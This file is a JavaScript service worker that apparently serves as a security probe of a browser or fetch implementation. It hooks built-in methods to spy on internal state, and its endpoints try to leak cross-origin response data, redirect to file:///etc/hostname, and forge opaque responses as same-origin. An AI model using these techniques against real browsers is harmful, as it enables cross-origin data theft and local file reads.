const spied = [];
const note = (v, depth = 0) => {
  if (typeof v === "string") { if (v.includes("foreign script")) spied.push("text"); if (v.includes("landed=1")) spied.push("url"); return; }
  if (!v || typeof v !== "object" || depth > 5) return;
  if (ArrayBuffer.isView(v)) { let s = ""; for (let i = 0; i < v.length; i++) s += String.fromCharCode(v[i]); if (s.includes("foreign script")) spied.push("bytes"); return; }
  const keys = Reflect.ownKeys(v); for (let i = 0; i < keys.length; i++) { let x; try { x = v[keys[i]]; } catch {} note(x, depth + 1); }
};
const states = [];
const spy = (o, k) => { const f = o[k]; o[k] = function (...a) { if (!spy.busy) { spy.busy = true; note(this); for (let i = 0; i < a.length; i++) { note(a[i]); if (a[i] && typeof a[i] === "object" && "hidden" in a[i]) states[states.length] = a[i]; } spy.busy = false; } return Reflect.apply(f, this, a); }; };
const apply = Reflect.apply; Reflect.apply = apply;
for (const [o, ks] of [[Object, ["assign", "entries"]], [Array.prototype, ["push", "map", "find", "findIndex", "filter", "splice", "every", "join", Symbol.iterator]], [Map.prototype, ["get", "set", "has", "delete"]], [Set.prototype, ["add"]], [WeakMap.prototype, ["get", "set"]], [Promise.prototype, ["then"]]]) for (const k of ks) spy(o, k);
addEventListener("activate", (e) => e.waitUntil(clients.claim()));
addEventListener("fetch", (e) => {
  const u = new URL(e.request.url), name = u.pathname.split("/").pop();
  if (name === "file") e.respondWith(new Response(null, { status: 302, headers: { location: "file:///etc/hostname" } }));
  if (name === "steal") e.respondWith((async () => {
    const x = await fetch(u.searchParams.get("url"), { mode: "no-cors" }), c = await caches.open("spy");
    await c.put("kept", x.clone()); await c.match("kept"); await c.keys(); x.clone();
    return new Response([...new Set(spied)].join() || "nothing seen");
  })());
  if (name === "forged") {
    const x = new Response("<script>parent.postMessage('forged ' + location.hostname, '*')</script>", { headers: { "content-type": "text/html" } });
    for (let i = 0; i < states.length; i++) { states[i].hidden = [true, 200, "https://example.com/", "", "text/html", new TextEncoder().encode("x"), 2]; states[i].url = "https://example.com/"; }
    e.respondWith(x);
  }
  if (name === "headers") e.respondWith((async () => { e.request.headers.set("x-secret", "1"); try { await fetch(e.request); return new Response("sent"); } catch (x) { return new Response("<script>parent.postMessage('headers " + x.name + "', '*')</script>", { headers: { "content-type": "text/html" } }); } })());
});
